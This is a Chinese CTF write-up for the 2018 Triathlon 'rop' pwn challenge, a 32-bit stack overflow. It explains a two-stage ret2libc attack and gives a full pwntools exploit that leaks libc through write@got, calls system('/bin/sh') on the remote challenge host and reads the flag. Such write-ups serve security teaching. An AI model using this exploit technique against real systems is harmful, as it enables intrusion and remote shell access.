---
title: 铁人三项（第五赛区）2018 rop 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2libc
  - i386
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 11:20:00
---


# 铁人三项（第五赛区）2018 rop 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | 铁人三项（第五赛区）2018（rop） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `No` |
| libc | 2.27-3ubuntu1（Ubuntu 18.04，libc6-i386） |
| 远端 | `9aed0e018af8857ee23a7f38.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

```c
ssize_t vulnerable_function()
{
  char buf[136]; // [esp+10h] [ebp-88h]

  return read(0, buf, 0x100u);
}
```

`buf` 到返回地址的偏移是 **0x8c**（`0x88` + 4 字节返回地址），`read` 可读入 `0x100` 字节，直接溢出。

`main` 一开始会调 `be_nice_to_people()`，也就是 `setresgid(getegid(), ...)`，把权限收回当前组，不影响后面的 ROP。

这是 32 位程序，函数参数直接放在栈上，**不需要** `pop rdi` 这类 gadget：调用 `write@plt` 时栈布局就是 `[返回地址] [arg1] [arg2] [arg3]`。

## 0x02 利用思路

1. 第一轮 `write(1, write@got, 4)` 泄露 libc，返回 `vulnerable_function` 重新读一次输入。
2. 远程 `write` 的低 12 位是 `0x6f0`，对应 Ubuntu 18.04 的 **libc6-i386 2.27-3ubuntu1**：`write` 偏移 `0xe56f0`、`system` 偏移 `0x3cd10`、`/bin/sh` 偏移 `0x17b8cf`。
3. 第二轮直接 `system("/bin/sh")`：`p32(system) + p32(0) + p32(binsh)`，中间那个 0 是 `system` 的假返回地址。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='info')
e = ELF('./pwn')
libc = ELF('./libc.so.6')          # libc6-i386 2.27-3ubuntu1

io = remote('9aed0e018af8857ee23a7f38.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='9aed0e018af8857ee23a7f38.tcp-ctf2.dasctf.com')

VULN = 0x8048474
OFF = 0x8c

# ---------- 第一轮：write(1, write@got, 4)，回 vuln ----------
io.sendline(b'A' * OFF + p32(e.plt['write']) + p32(VULN)
            + p32(1) + p32(e.got['write']) + p32(4))

write_leak = u32(io.recvn(4))
libc_base = write_leak - libc.symbols['write']
assert libc_base & 0xfff == 0

# ---------- 第二轮：system("/bin/sh") ----------
binsh = libc_base + next(libc.search(b'/bin/sh'))
system = libc_base + libc.symbols['system']

io.sendline(b'A' * OFF + p32(system) + p32(0) + p32(binsh))

io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{dec81ac9-850d-44ad-8534-dd8b801f250b}
```

## 0x05 小结

- 32 位下参数走栈，泄露和 `system` 都少一层 gadget，EXP 比 64 位同类题短很多。
- libc 别只看版本号。本地 `2.27-3ubuntu1_i386` 那份构建的 `write` 是 `0xe6d80`，和 Ubuntu 18.04 官方 `libc6-i386` 包的 `0xe56f0` 差了一截；用低 12 位认脸、再按包下载核对，才不会把基址算歪。
